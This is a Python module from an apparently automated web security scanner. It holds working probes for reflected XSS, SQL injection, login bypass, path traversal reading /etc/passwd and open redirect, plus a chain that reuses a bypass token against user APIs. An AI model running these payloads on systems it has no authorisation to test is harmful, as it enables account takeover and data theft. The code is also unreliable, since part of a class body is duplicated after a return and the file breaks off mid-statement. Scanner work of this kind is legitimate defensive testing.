"""Active web probes (non-destructive, proof-of-concept only, rate-limited).

Each probe returns evidence-backed findings. Probes only run against targets
explicitly in scope; payloads stop at proof of reflection/error/boolean diff,
authentication bypass, redirect, traversal read, or unauthenticated API data.
"""
from __future__ import annotations

import asyncio
import base64
import difflib
import json
import random
import re
import urllib.parse
from dataclasses import dataclass, field

from .websec_http import CrawlResult, HttpResp, HttpSession, _SKIP_PATH_WORDS
from .websec_passive import make_finding

_SQL_ERROR_RE = re.compile(
    r"(SQL syntax|You have an error in your SQL|mysql_fetch|mysqli_|Warning:\s*mysql|"
    r"ORA-\d{5}|quoted string not properly terminated|unclosed quotation mark after the character string|"
    r"SQLite/JDBCDriver|SQLite\.Exception|System\.Data\.SQLite|Microsoft OLE DB|ODBC SQL Server Driver|"
    r"PostgreSQL\.*ERROR|PG::SyntaxError|invalid input syntax for type|"
    r"java\.sql\.SQLException|javax\.persistence|org\.hibernate|SequelizeDatabaseError|"
    r"SQLSTATE\[|syntax error at or near|unterminated quoted string)", re.I)

_HIGH_VALUE_PARAMS = {
    "q", "query", "search", "s", "id", "uid", "user", "username", "email", "login",
    "name", "page", "file", "path", "url", "next", "redirect", "return", "returnurl",
    "content", "view", "msg", "message", "input", "term", "sort", "order", "filter",
    "title", "comment", "cat", "category", "product", "item", "doc", "document",
    "template", "include", "lang", "password", "pass", "passw", "pwd", "token",
}
_REDIRECT_PARAMS = re.compile(
    r"^(?:url|uri|next|redirect|redirect_uri|redirect_url|return|returnurl|return_url|"
    r"returnto|return_to|continue|dest|destination|goto|target|redir|callback|"
    r"callbackurl|link|forward|to|out|viewurl)$", re.I)
_TRAVERSAL_PARAMS = re.compile(
    r"^(?:file|filename|filepath|path|page|template|include|doc|document|dir|directory|"
    r"folder|download|img|image|load|read|view|src|resource|attachment)$", re.I)
_SQL_STRONG_PARAMS = re.compile(
    r"^(?:id|uid|user|username|uname|email|login|pass|passw|password|pwd|product|item|"
    r"cat|category|page|num|number|order|sort|year|month|account|acct|customer|cust|"
    r"code|key|value|pid|nid|sid|bid)$", re.I)
_SQL_WEAK_PARAMS = re.compile(r"^(?:q|query|search|s|name|title|filter|term)$", re.I)
_SAFE_GET_SKIP = re.compile(
    r"(?i)(logout|signout|delete|remove|destroy|basket|order|checkout|address|card|"
    r"payment|upload|save|create|update|reset|apply|coupon|quantity|delivery|feedback|"
    r"captcha|profile|avatar|change|set|add|edit|put|patch|post)")
_CSRF_TOKEN_RE = re.compile(r"(?i)(csrf|xsrf|authenticity|_token|nonce)")
_BENIGN_MARK = "akref"


@dataclass
class Point:
    url: str
    method: str = "GET"
    params: dict[str, str] = field(default_factory=dict)
    source: str = "link"
    form_index: int = -1

    def send_args(self, overrides: dict[str, str] | None = None) -> tuple[str, str | None]:
        p = dict(self.params)
        p.update(overrides or {})
        if self.method == "GET":
            sep = "&" if "?" in self.url else "?"
            return self.url + (sep + urllib.parse.urlencode(p) if p else ""), None
        return self.url, urllib.parse.urlencode(p)

    def has_password(self) -> bool:
        return any(re.search(r"pass|pwd", k, re.I) for k in self.params)


def _scan_quote(seg: str) -> str:
    """Return the currently open attribute quote ('\"', \"'\" or '') in a tag segment."""
    quote = ""
    for ch in seg:
        if quote:
            if ch == quote:
                quote = ""
        elif ch in ('"', "'"):
            quote = ch
    return quote


def _xss_context(body: str, marker: str) -> dict:
    """Classify where the marker landed so payloads match the real context."""
    idx = body.find(marker)
    if idx < 0:
        return {"mode": "body"}
    before = body[max(0, idx - 900):idx]
    lower = before.lower()
    # HTML comment
    if lower.rfind("<!--") > lower.rfind("-->"):
        return {"mode": "comment"}
    # rawtext elements whose content is not parsed as HTML until the closing tag
    for rt in ("textarea", "title", "style", "noscript", "xmp"):
        lo, lc = lower.rfind("<" + rt), lower.rfind("</" + rt)
        if lo > lc:
            if ">" in lower[lo:]:
                return {"mode": "rawtext", "tag": rt}
            # inside the opening tag itself (attribute context)
            return {"mode": "tag", "tag": rt, "quote": _scan_quote(before[lower.rfind("<") if lower.rfind("<") >= 0 else 0:])}
    # script element: opening tag vs inline content
    so, sc = lower.rfind("<script"), lower.rfind("</script")
    if so > sc:
        after = lower[so:]
        if ">" not in after:
            lt = lower.rfind("<")
            return {"mode": "tag", "tag": "script", "quote": _scan_quote(before[lt:])}
        content = before[so + after.find(">") + 1:]
        cur = content.rsplit("\n", 1)[-1]
        mq = re.search(r"""(["'])(?:(?!\1).)*$""", cur)
        return {"mode": "script", "quote": mq.group(1) if mq else ""}
    # inside any other tag?
    lt, gt = lower.rfind("<"), lower.rfind(">")
    if lt > gt:
        tagm = re.match(r"<\s*([a-zA-Z0-9]+)", before[lt:])
        tag = tagm.group(1).lower() if tagm else ""
        return {"mode": "tag", "tag": tag, "quote": _scan_quote(before[lt:])}
    return {"mode": "body"}


def _xss_payloads(ctx: dict, marker: str) -> list[str]:
    mode, quote = ctx.get("mode"), ctx.get("quote", "")
    if mode == "comment":
        return [f"{marker}--><svg/onload=alert(1)>", f"{marker}--><script>alert(1)</script>"]
    if mode == "rawtext":
        tag = ctx.get("tag", "textarea")
        return [f"{marker}</{tag}><svg/onload=alert(1)>", f"{marker}</{tag}><script>alert(1)</script>"]
    if mode == "script":
        if quote == "'":
            return [f"{marker}';alert(1);//", f"{marker}'</script><svg/onload=alert(1)>"]
        if quote == '"':
            return [f'{marker}";alert(1);//', f'{marker}"</script><svg/onload=alert(1)>']
        return [f"{marker};alert(1)//", f"{marker}\n;alert(1)//",
                f"{marker}</script><svg/onload=alert(1)>"]
    if mode == "tag":
        tag = ctx.get("tag", "")
        if quote == '"':
            if tag == "script":
                return [f'{marker}"></script><svg/onload=alert(1)>']
            return [f'{marker}"><svg/onload=alert(1)>', f'{marker}"><img src=x onerror=alert(1)>']
        if quote == "'":
            if tag == "script":
                return [f"{marker}'></script><svg/onload=alert(1)>"]
            return [f"{marker}'><svg/onload=alert(1)>", f"{marker}'><img src=x onerror=alert(1)>"]
        # unquoted attribute value
        if tag == "script":
            return [f"{marker}></script><svg/onload=alert(1)>"]
        return [f"{marker} onmouseover=alert(1) autofocus x=",
                f"{marker} autofocus onfocus=alert(1) x="]
    return [f"{marker}<svg/onload=alert(1)>", f"{marker}<script>alert(1)</script>",
            f"{marker}<img src=x onerror=alert(1)>"]


_DANGER_TOKENS = ("<svg/onload=alert(1)>", "<img src=x onerror=alert(1)>",
                  "<script>alert(1)</script>", "';alert(1);//", '";alert(1);//',
                  ";alert(1)//", "onmouseover=alert(1)", "onfocus=alert(1)", "alert(1)</svg>")


async def probe_xss(session: HttpSession, point: Point, param: str) -> list[dict]:
    marker = f"ak{random.randrange(1000, 99999)}x"
    canary = await _send(session, point, {param: marker})
    if canary.status == 0 or marker not in canary.body:
        return []
    ctx = _xss_context(canary.body, marker)
    for payload in _xss_payloads(ctx, marker):
        r = await _send(session, point, {param: payload})
        if r.status == 0 or marker not in r.body or payload not in r.body:
            continue
        dangerous = any(tok in payload and tok in r.body for tok in _DANGER_TOKENS)
        if not dangerous:
            continue
        if ctx.get("mode") == "script":
            # confirm injection is inside the script element (or closes it)
            j = r.body.find(payload)
            pre = r.body[max(0, j - 600):j].lower()
            confirmed = (pre.rfind("<script") > pre.rfind("</script")) or "</script>" in payload
            if not confirmed:
                continue
        url, body = point.send_args({param: payload})
        proof_body = _snippet(r.body, payload, 280)
        proof = (f"Request: {point.method} {url[:400]}\n"
                 f"Payload ({param}): {payload}\n"
                 f"Response HTTP {r.status} contains payload unescaped: …{proof_body[:340]}…")
        mode_desc = ctx.get("mode", "body")
        if ctx.get("tag"):
            mode_desc += f"<{ctx.get('tag')}>"
        return [make_finding(
            point.url, f"Reflected Cross-Site Scripting (XSS) in parameter '{param}'", "high", "xss",
            confidence=0.95,
            detail={"param": param, "method": point.method, "payload": payload,
                    "url": url[:500], "source": point.source, "context": mode_desc},
            proof=proof,
            explanation="The parameter value is echoed into the page without context-aware encoding, "
                        "so browser-executable HTML/JavaScript can be injected.",
            impact="An attacker can run JavaScript in a victim's session (steal cookies, act as the user, "
                   "modify the page) by sending a crafted link.")]
    return []
    url: str
    method: str = "GET"
    params: dict[str, str] = field(default_factory=dict)
    source: str = "link"
    form_index: int = -1

    def send_args(self, overrides: dict[str, str] | None = None) -> tuple[str, str | None]:
        p = dict(self.params)
        p.update(overrides or {})
        if self.method == "GET":
            sep = "&" if "?" in self.url else "?"
            return self.url + (sep + urllib.parse.urlencode(p) if p else ""), None
        return self.url, urllib.parse.urlencode(p)

    def has_password(self) -> bool:
        return any(re.search(r"pass|pwd", k, re.I) for k in self.params)


def _split_base(url: str) -> tuple[str, dict]:
    ps = urllib.parse.urlsplit(url)
    base = urllib.parse.urlunsplit((ps.scheme, ps.netloc, ps.path or "/", "", ""))
    q = {k: (v or "1") for k, v in urllib.parse.parse_qsl(ps.query, keep_blank_values=True)}
    return base, q


def build_points(crawl: CrawlResult, max_points: int = 16) -> list[Point]:
    """Turn discovered links + forms into bounded, deduped injection points."""
    points: list[Point] = []
    seen: set[tuple] = set()
    urls = [crawl.seed] + list(crawl.links) + [p.url for p in crawl.pages]
    for u in urls:
        ps = urllib.parse.urlsplit(u)
        if not ps.query:
            continue
        full_path = (ps.path or "/") + "?" + ps.query
        if _SKIP_PATH_WORDS.search(full_path):
            continue
        pairs = urllib.parse.parse_qsl(ps.query, keep_blank_values=True)
        if not pairs:
            continue
        base = urllib.parse.urlunsplit((ps.scheme, ps.netloc, ps.path or "/", "", ""))
        params = {k: (v if v != "" else "1") for k, v in pairs}
        key = ("GET", base, tuple(sorted(params.keys())))
        if key in seen:
            continue
        seen.add(key)
        points.append(Point(url=base, method="GET", params=params, source="link"))
    for idx, f in enumerate(crawl.forms):
        inputs = [i for i in f["inputs"] if i.get("name") and i.get("type") not in ("hidden",)]
        if not inputs:
            continue
        action = f.get("action") or crawl.seed
        base, qparams = _split_base(action)
        if _SKIP_PATH_WORDS.search(base):
            continue
        params = dict(qparams)
        for i in inputs[:8]:
            t = (i.get("type") or "text").lower()
            val = str(i.get("value") or "")
            if t == "password":
                val = "Passw0rd!23"
            elif t in ("checkbox", "radio"):
                val = val or "on"
            elif not val:
                val = "1" if t in ("number", "range") else "test"
            params.setdefault(i["name"], val)
        if not params:
            continue
        method = (f.get("method") or "GET").upper()
        if method not in ("GET", "POST"):
            method = "GET"
        key = (method, base, tuple(sorted(params.keys())))
        if key in seen:
            continue
        seen.add(key)
        points.append(Point(url=base, method=method, params=params, source="form", form_index=idx))

    def priority(p: Point) -> tuple[int, int]:
        has_pw = 1 if p.has_password() else 0
        hit = sum(1 for k in p.params if k.lower() in _HIGH_VALUE_PARAMS
                  or _REDIRECT_PARAMS.match(k) or _TRAVERSAL_PARAMS.match(k))
        return (0 if has_pw else 1, -hit)

    points.sort(key=priority)
    if len(points) <= max_points:
        return points
    # Diversity selection: round-robin across first path segments so one juicy
    # category (e.g. many /angular/... pages) cannot starve the rest of the site.
    groups: dict[str, list[Point]] = {}
    for p in points:
        seg = (urllib.parse.urlsplit(p.url).path.strip("/").split("/") or ["_root"])[0] or "_root"
        groups.setdefault(seg, []).append(p)
    ordered_groups = list(groups.values())
    selected: list[Point] = []
    depth = 0
    while len(selected) < max_points and any(depth < len(g) for g in ordered_groups):
        for g in ordered_groups:
            if depth < len(g):
                selected.append(g[depth])
                if len(selected) >= max_points:
                    break
        depth += 1
    return selected


def _resolve_point(base_points: list[Point], url: str, param: str) -> Point | None:
    for p in base_points:
        if p.url == url and param in p.params:
            return p
    # allow URL-with-query match from LLM
    ps = urllib.parse.urlsplit(url)
    base = urllib.parse.urlunsplit((ps.scheme, ps.netloc, ps.path or "/", "", ""))
    for p in base_points:
        if p.url == base and (param in p.params or not param):
            return p
    return None


async def _send(session: HttpSession, point: Point, overrides: dict[str, str] | None = None,
                *, headers: dict | None = None, follow: bool = False) -> HttpResp:
    url, body = point.send_args(overrides)
    if point.method == "GET":
        return await session.request(url, method="GET", headers=headers, follow=follow)
    return await session.request(url, method="POST", data=body, headers=headers, follow=follow)


def _norm(s: str, limit: int = 3500) -> str:
    s = re.sub(r"<script\b.*?</script>|<style\b.*?</style>", " ", s or "", flags=re.I | re.S)
    s = re.sub(r"<[^>]+>", " ", s)
    s = re.sub(r"\s+", " ", s).strip().lower()
    return s[:limit]


def _sim(a: str, b: str) -> float:
    return difflib.SequenceMatcher(None, _norm(a), _norm(b), autojunk=False).ratio()


def _snippet(body: str, needle: str, width: int = 140) -> str:
    i = body.find(needle)
    if i < 0:
        return ""
    lo = max(0, i - width // 2)
    return re.sub(r"\s+", " ", body[lo:i + len(needle) + width // 2]).strip()


# ---------------------------------------------------------------------------
# SQL injection: error-based, boolean-based, login bypass
# ---------------------------------------------------------------------------
async def probe_sqli(session: HttpSession, point: Point, param: str,
                     baseline: HttpResp) -> list[dict]:
    base_val = point.params.get(param, "1")
    out: list[dict] = []
    # 1) error-based (single quote)
    err_payload = base_val + "'"
    r = await _send(session, point, {param: err_payload})
    m = _SQL_ERROR_RE.search(r.body or "") if r.status else None
    if m and not _SQL_ERROR_RE.search(baseline.body or ""):
        excerpt = _snippet(r.body, m.group(0), 240)
        url, _ = point.send_args({param: err_payload})
        out.append(make_finding(
            point.url, f"SQL injection (error-based) in parameter '{param}'", "high", "sqli",
            confidence=0.95,
            detail={"param": param, "method": point.method, "payload": err_payload,
                    "db_error": m.group(0), "url": url[:500]},
            proof=f"Request: {point.method} {url[:400]}\nPayload: {err_payload}\n"
                  f"DB error signature '{m.group(0)}' appeared in HTTP {r.status}: …{excerpt[:300]}…",
            explanation="Appending a single quote triggers a database syntax error, meaning input is "
                        "concatenated into a SQL query.",
            impact="An attacker can read/modify database contents, bypass authentication or extract credentials."))
        return out

    # 2) boolean-based (only on plausible SQL parameters / login forms)
    is_num = bool(re.fullmatch(r"-?\d+", base_val.strip()))
    strong = bool(_SQL_STRONG_PARAMS.match(param)) or point.has_password()
    weak = bool(_SQL_WEAK_PARAMS.match(param))
    if not (is_num or strong) or weak and not is_num:
        return out
    baseline2 = await _send(session, point, {})
    if baseline2.status == 0 or _sim(baseline.body, baseline2.body) < 0.985:
        return out
    if is_num:
        styles = [("numeric", f"{base_val} AND 1=1", f"{base_val} AND 1=2"),
                  ("string", f"{base_val}' AND '1'='1", f"{base_val}' AND '1'='2")]
    else:
        styles = [("string", f"{base_val}' AND '1'='1", f"{base_val}' AND '1'='2"),
                  ("comment", f"{base_val}' AND 1=1-- -", f"{base_val}' AND 1=2-- -")]
    hits = 0
    proofs: list[str] = []
    best_tf = 1.0
    best_gap = 0.0
    for name, tv, fv in styles:
        rt = await _send(session, point, {param: tv})
        rf = await _send(session, point, {param: fv})
        if rt.status == 0 or rf.status == 0:
            continue
        if _SQL_ERROR_RE.search(rt.body) or _SQL_ERROR_RE.search(rf.body):
            continue
        sim_tf = _sim(rt.body, rf.body)
        sim_bt = _sim(baseline.body, rt.body)
        sim_bf = _sim(baseline.body, rf.body)
        len_t, len_f = len(rt.body), len(rf.body)
        significant = sim_tf < 0.985 or abs(len_t - len_f) > 40
        if significant and sim_bt > sim_bf + 0.008:
            hits += 1
            best_tf = min(best_tf, sim_tf)
            best_gap = max(best_gap, sim_bt - sim_bf)
            proofs.append(f"{name}: TRUE len={len_t} (sim baseline {sim_bt:.3f}) vs "
                          f"FALSE len={len_f} (sim baseline {sim_bf:.3f}), T/F sim {sim_tf:.3f}; "
                          f"T payload={tv!r}, F payload={fv!r}")
    if proofs and (hits >= 2 or (hits >= 1 and best_tf < 0.95 and best_gap > 0.02)):
        out.append(make_finding(
            point.url, f"SQL injection (boolean-based blind) in parameter '{param}'", "high", "sqli",
            confidence=0.85,
            detail={"param": param, "method": point.method, "payloads": proofs,
                    "url": point.send_args({param: styles[0][1]})[0][:500]},
            proof="Boolean condition changed the response consistently:\n" + "\n".join(proofs)[:900],
            explanation="Supplying always-true vs always-false SQL conditions changes the page content, "
                        "showing the parameter controls a SQL query.",
            impact="An attacker can infer database contents bit-by-bit (blind SQL injection), including credentials."))
    return out


async def probe_login_bypass(session: HttpSession, point: Point) -> list[dict]:
    """Test a password form for SQL-injection authentication bypass (max 3 payloads)."""
    pw_fields = [k for k in point.params if re.search(r"pass|pwd", k, re.I)]
    if not pw_fields:
        return []
    pw = pw_fields[0]
    user_fields = [k for k in point.params if k != pw and not re.search(r"csrf|token|submit", k, re.I)]
    if not user_fields:
        return []
    uf = user_fields[0]
    rnd = random.randrange(100000, 999999)
    base_ov = {uf: f"akuser{rnd}@example.invalid", pw: f"WrongPass#{rnd}"}
    base = await _send(session, point, base_ov)
    if base.status == 0:
        return []
    base_low = (base.body or "").lower()
    base_fail_terms = re.search(r"(invalid|incorrect|failed|error|denied|try again|wrong|not found)", base_low)
    base_cookies = {c.split("=", 1)[0].strip(): c for c in base.set_cookies}
    payloads = ["' OR '1'='1' -- ", "' OR 1=1-- -", "admin'-- -"]
    for payload in payloads:
        ov = {uf: payload, pw: "x"}
        r = await _send(session, point, ov, follow=False)
        if r.status == 0:
            continue
        body_low = (r.body or "").lower()
        new_cookies = []
        for c in r.set_cookies:
            name = c.split("=", 1)[0].strip()
            val = c.split("=", 1)[1].split(";", 1)[0] if "=" in c else ""
            if name not in base_cookies and len(val) > 8:
                new_cookies.append(name)
        auth_cookie = any(re.search(r"sess|token|jwt|auth|login", n, re.I) for n in new_cookies)
        redirected = r.status in (301, 302, 303, 307, 308) and r.location and not re.search(
            r"login|signin|error|index\.jsp$|/$", r.location, re.I)
        success_words = re.search(r"(logout|sign out|my account|dashboard|welcome|profile|account summary)", body_low)
        fail_words = re.search(r"(invalid|incorrect|failed|denied|try again|wrong|login)", body_low)
        logged_in = False
        if auth_cookie:
            logged_in = True
        elif redirected and (base.status != r.status or base.location != r.location):
            logged_in = True
        elif success_words and not fail_words and (base_fail_terms or base.status >= 400 or base.status == 200):
            logged_in = True
        if logged_in and not (base_fail_terms is None and not base_cookies and base.status in (200, 302)):
            url, body = point.send_args(ov)
            # Precompute outside the f-string: backslashes in f-string
            # expressions are a SyntaxError before Python 3.12 (PEP 701).
            excerpt = re.sub(r"\s+", " ", r.body[:220])
            proof = (f"Baseline invalid login -> HTTP {base.status} {base.location[:120]} "
                     f"cookies={sorted(base_cookies)}\n"
                     f"Payload ({uf}={payload!r}, {pw}='x') -> HTTP {r.status} {r.location[:120]} "
                     f"new_cookies={new_cookies}\n"
                     f"Response excerpt: {excerpt}")
            return [make_finding(
                point.url, f"SQL injection authentication bypass in login form ({uf})", "high",
                "sqli_auth_bypass", confidence=0.85,
                detail={"user_field": uf, "password_field": pw, "payload": payload,
                        "baseline_status": base.status, "payload_status": r.status,
                        "payload_location": r.location[:200], "new_cookies": new_cookies},
                proof=proof,
                explanation="Logging in with a SQL injection payload in the username field succeeded where "
                            "normal invalid credentials fail.",
                impact="An attacker can log in as another user (often admin) without knowing any password.")]
    return []


# ---------------------------------------------------------------------------
# open redirect / path traversal / API exposure / CSRF
# ---------------------------------------------------------------------------
async def probe_open_redirect(session: HttpSession, point: Point, param: str) -> list[dict]:
    target = "https://example.invalid/akredirect"
    for val in (target, "//example.invalid/akredirect"):
        r = await _send(session, point, {param: val}, follow=False)
        if r.status in (301, 302, 303, 307, 308) and "example.invalid" in (r.location or ""):
            url, _ = point.send_args({param: val})
            return [make_finding(
                point.url, f"Open redirect in parameter '{param}'", "medium", "open_redirect",
                confidence=0.95,
                detail={"param": param, "payload": val, "status": r.status,
                        "location": r.location[:300], "url": url[:500]},
                proof=f"Request: {point.method} {url[:400]}\nResponse: HTTP {r.status}\n"
                      f"Location: {r.location[:200]}",
                explanation="The application redirects to an attacker-controlled URL supplied in a parameter.",
                impact="Attackers can craft trusted-looking links that bounce victims to phishing/malware sites "
                       "or steal OAuth tokens.")]
    return []


async def probe_path_traversal(session: HttpSession, point: Point, param: str) -> list[dict]:
    for val in ("../../../../etc/passwd", "....//....//....//....//etc/passwd",
                "..%2f..%2f..%2f..%2fetc%2fpasswd"):
        r = await _send(session, point, {param: val})
        if r.status and ("root:x:0:0:" in r.body or "root:*:0:0:" in r.body):
            url, _ = point.send_args({param: val})
            i = r.body.find("root:")
            excerpt = r.body[max(0, i - 40):i + 140]
            return [make_finding(
                point.url, f"Path traversal / local file read in parameter '{param}'", "high",
                "path_traversal", confidence=0.95,
                detail={"param": param, "payload": val, "url": url[:500],
                        "evidence_excerpt": excerpt[:300]},
                proof=f"Request: {point.method} {url[:400]}\nResponse contains /etc/passwd:\n{excerpt[:400]}",
                explanation="The parameter is used to build a filesystem path without sanitization; "
                            "'../' sequences escape the intended directory.",
                impact="An attacker can read arbitrary files (system configs, credentials, source code) from the server.")]
    return []


def _normalize_endpoint(ep: str) -> str:
    ep = re.sub(r"\$\{[^}]*\}", "1", ep)
    ep = re.sub(r"\{[^}]*\}", "1", ep)
    ep = re.sub(r":[A-Za-z_][A-Za-z0-9_]*", "1", ep)
    ep = ep.split("?", 1)[0]
    return ep


def _mask_value(v) -> str:
    s = str(v)
    if "@" in s:
        a, _, b = s.partition("@")
        return (a[:2] + "***@" + b) if a else "***@" + b
    return (s[:2] + "***") if len(s) > 4 else "***"


async def probe_api_endpoints(session: HttpSession, crawl: CrawlResult, *, extra: list[str] | None = None,
                              max_probe: int = 12) -> list[dict]:
    cands: list[str] = []
    seen = set()
    for ep in (extra or []) + list(crawl.api_endpoints):
        norm = _normalize_endpoint(ep)
        if not norm.startswith("/") or len(norm) > 120:
            continue
        if _SAFE_GET_SKIP.search(norm) or _SKIP_PATH_WORDS.search(norm):
            continue
        if norm in seen:
            continue
        seen.add(norm); cands.append(norm)
    cands = cands[:max_probe]
    if not cands:
        return []
    origin = crawl.origin

    async def one(path: str):
        r = await session.request(origin + path, follow=False)
        return path, r

    results = await asyncio.gather(*(one(p) for p in cands), return_exceptions=True)
    findings: list[dict] = []
    public: list[dict] = []
    sensitive_keys = {"password", "email", "role", "deluxetoken", "totpsecret", "lastloginip",
                      "username", "token", "secret", "ssn", "creditcard", "phone", "address",
                      "passwordhash", "hashedpassword", "salt"}
    for item in results:
        if not isinstance(item, tuple):
            continue
        path, r = item
        if not isinstance(r, HttpResp) or r.status != 200:
            continue
        ct = r.content_type
        text = r.body.strip()
        if "json" not in ct and not text[:1] in ("{", "["):
            continue
        try:
            data = json.loads(text[:400_000])
        except Exception:
            continue
        entries = data if isinstance(data, list) else (data.get("data") if isinstance(data, dict) else None)
        if not isinstance(entries, list):
            entries = [data] if isinstance(data, dict) else []
        keys_found: set[str] = set()
        for e in entries[:20]:
            if isinstance(e, dict):
                keys_found.update(k.lower() for k in e.keys())
        sens = sorted(keys_found & sensitive_keys)
        public.append({"path": path, "status": r.status, "size": len(r.body),
                       "items": len(entries), "keys": sorted(keys_found)[:12]})
        # high-signal: user/account records with sensitive keys exposed without auth
        if sens and any(k in keys_found for k in ("email", "password", "passwordhash", "totpsecret",
                                                 "role", "token", "secret")) and \
                re.search(r"(?i)(user|account|admin|customer|profile|member|staff|client|auth|session)", path):
            sample = {}
            for k in ("email", "role", "username", "password", "totpSecret", "deluxeToken"):
                if entries and isinstance(entries[0], dict) and k in entries[0]:
                    sample[k] = _mask_value(entries[0][k])
            findings.append(make_finding(
                origin + path, "Unauthenticated API exposes sensitive user/account data", "high",
                "api_exposure", confidence=0.9,
                detail={"path": path, "records": len(entries), "fields": sorted(keys_found)[:25],
                        "masked_sample": sample},
                proof=f"GET {origin + path} -> HTTP 200 ({len(r.body)} bytes, {len(entries)} records)\n"
                      f"Fields exposed without authentication: {', '.join(sorted(keys_found)[:12])}\n"
                      f"Masked sample: {json.dumps(sample)[:250]}",
                explanation="A read API returns account records to unauthenticated callers.",
                impact="Personal data (emails, password hashes/tokens, roles) can be harvested by anyone."))
    if public and not findings:
        # one consolidated info finding for transparency (helps the LLM plan deeper manual tests)
        rows = ", ".join(f"{p['path']} ({p['items']} items)" for p in public[:8])
        findings.append(make_finding(
            origin, "Public API endpoints discovered from client JavaScript", "info", "info",
            confidence=0.9, validation="validated",
            detail={"endpoints": public[:20]},
            proof=f"Unauthenticated GET requests returned JSON: {rows}",
            explanation="These API routes are intentionally or unintentionally public; review whether each should require auth.",
            impact="Public data/API surface informs further testing; not a vulnerability by itself."))
    return findings


def probe_csrf(crawl: CrawlResult) -> list[dict]:
    weak: list[dict] = []
    for f in crawl.forms:
        if (f.get("method") or "").upper() != "POST":
            continue
        names = [i.get("name", "") for i in f["inputs"]]
        if not any(_CSRF_TOKEN_RE.search(n) for n in names):
            weak.append({"action": f["action"], "fields": names[:8]})
        if len(weak) >= 5:
            break
    if not weak:
        return []
    return [make_finding(
        crawl.seed, f"POST form(s) without visible anti-CSRF token ({len(weak)})", "low", "csrf",
        confidence=0.5, validation="potential",
        detail={"forms": weak},
        proof="POST forms without csrf/xsrf/token field: " + ", ".join(
            urllib.parse.urlsplit(w["action"]).path for w in weak),
        explanation="Forms that change state do not include an anti-CSRF token field (heuristic: token may still be checked via header/cookie).",
        impact="If unverified server-side, another site could submit these forms as a logged-in victim.")]


# ---------------------------------------------------------------------------
# JSON API login bypass + authenticated exploit chain
# ---------------------------------------------------------------------------
_JSON_HEADERS = {"Content-Type": "application/json", "Accept": "application/json"}
_LOGIN_PATH_RE = re.compile(r"(?i)(login|signin|sign-in|sign_in|authenticate|auth/token|/token)$")
_SENSITIVE_GET_RE = re.compile(r"(?i)(user|account|admin|customer|member|staff|client)")


def _json_body(text: str):
    try:
        return json.loads(text or "")
    except Exception:
        return None


def _deep_find_token(obj, depth: int = 0) -> str | None:
    if depth > 6:
        return None
    if isinstance(obj, dict):
        for k, v in obj.items():
            if isinstance(v, str) and len(v) >= 20 and re.fullmatch(
                    r"(?i)(token|access_?token|jwt|id_?token|auth_?token|bearer|session_?token)", k):
                return v
            sub = _deep_find_token(v, depth + 1)
            if sub:
                return sub
    elif isinstance(obj, list):
        for v in obj[:6]:
            sub = _deep_find_token(v, depth + 1)
            if sub:
                return sub
    return None


def _jwt_claims(token: str) -> dict:
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return {}
        payload = parts[1] + "=" * (-len(parts[1]) % 4)
        data = json.loads(base64.urlsafe_b64decode(payload.encode()).decode(errors="replace"))
        if isinstance(data, dict) and isinstance(data.get("data"), dict):
            return data["data"]
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def _data_rows(data) -> list[dict]:
    if isinstance(data, list):
        return [x for x in data if isinstance(x, dict)][:50]
    if isinstance(data, dict):
        for key in ("data", "users", "records", "items", "results", "feedbacks"):
            val = data.get(key)
            if isinstance(val, list):
                return [x for x in val if isinstance(x, dict)][:50]
        return [data]
    return []


async def probe_api_login(session: HttpSession, crawl: CrawlResult, *,
                          extra: list[str] | None = None, max_endpoints: int = 4,
                          max_chain_gets: int = 4) -> list[dict]:
    """Try SQLi auth bypass on JSON login APIs found in JavaScript, then use the
    issued bearer token (in memory only, never logged) to check whether admin/
    user endpoints expose sensitive records (full exploit chain proof)."""
    origin = crawl.origin
    login_cands: list[str] = []
    seen = set()
    for ep in list(crawl.api_endpoints) + list(extra or []):
        norm = _normalize_endpoint(ep)
        if not norm.startswith("/") or norm in seen or len(norm) > 120:
            continue
        if "logout" in norm.lower() or not _LOGIN_PATH_RE.search(norm):
            continue
        seen.add(norm)
        login_cands.append(norm)
    login_cands = login_cands[:max_endpoints]
    if not login_cands:
        return []
    findings: list[dict] = []
    rnd = random.randrange(100000, 999999)
    for path in login_cands:
        url = origin + path
        bad = {"email": f"nouser{rnd}@example.invalid", "username": f"nouser{rnd}",
               "password": f"WrongPass#{rnd}"}
        base = await session.request(url, method="POST", data=json.dumps(bad),
                                     headers=_JSON_HEADERS, follow=False)
        if base.status == 0:
            continue
        base_data = _json_body(base.body)
        if base_data is not None and _deep_find_token(base_data):
            continue  # endpoint authenticates anything: not a useful signal
        for payload in ("' OR 1=1--", "' OR '1'='1' -- ", "admin'-- -"):
            body = {"email": payload, "username": payload, "password": "x"}
            r = await session.request(url, method="POST", data=json.dumps(body),
                                      headers=_JSON_HEADERS, follow=False)
            if r.status == 0:
                continue
            data = _json_body(r.body)
            token = _deep_find_token(data) if data is not None else None
            if not token:
                continue
            claims = _jwt_claims(token)
            acct = {}
            if claims.get("email"):
                acct["email"] = _mask_value(claims["email"])
            if claims.get("role"):
                acct["role"] = str(claims["role"])[:30]
            acct_txt = ("; token claims: " + ", ".join(f"{k}={v}" for k, v in acct.items())) if acct else ""
            proof = (f"Request: POST {url}\n"
                     f"Body: {json.dumps(body)}\n"
                     f"Baseline invalid credentials: HTTP {base.status}\n"
                     f"Payload response: HTTP {r.status}, authentication token issued "
                     f"({len(token)} chars, value withheld){acct_txt}")
            findings.append(make_finding(
                url, f"SQL injection authentication bypass in JSON login API ({path})", "high",
                "sqli_auth_bypass", confidence=0.9,
                detail={"endpoint": path, "payload": payload, "baseline_status": base.status,
                        "payload_status": r.status, "token_length": len(token),
                        "account": acct, "email_field": "email", "password_field": "password"},
                proof=proof,
                explanation="The JSON login endpoint treats the email/username field as SQL, so a payload "
                            "logs in as an existing account (here with an admin-level token) without a password.",
                impact="An attacker can take over an account (often administrator) and obtain a valid session token."))
            # --- exploit chain: use the token to check sensitive API endpoints ---
            get_cands: list[str] = []
            gseen = set()
            for ep in list(crawl.api_endpoints) + list(extra or []):
                norm = _normalize_endpoint(ep)
                if not norm.startswith("/") or norm in gseen or norm in login_cands:
                    continue
                if not _SENSITIVE_GET_RE.search(norm) or _SAFE_GET_SKIP.search(norm) or \
                        _SKIP_PATH_WORDS.search(norm):
                    continue
                gseen.add(norm)
                get_cands.append(norm)
            sensitive_keys = {"email", "password", "passwordhash", "hashedpassword", "role",
                              "totpsecret", "deluxetoken", "lastloginip", "username", "token",
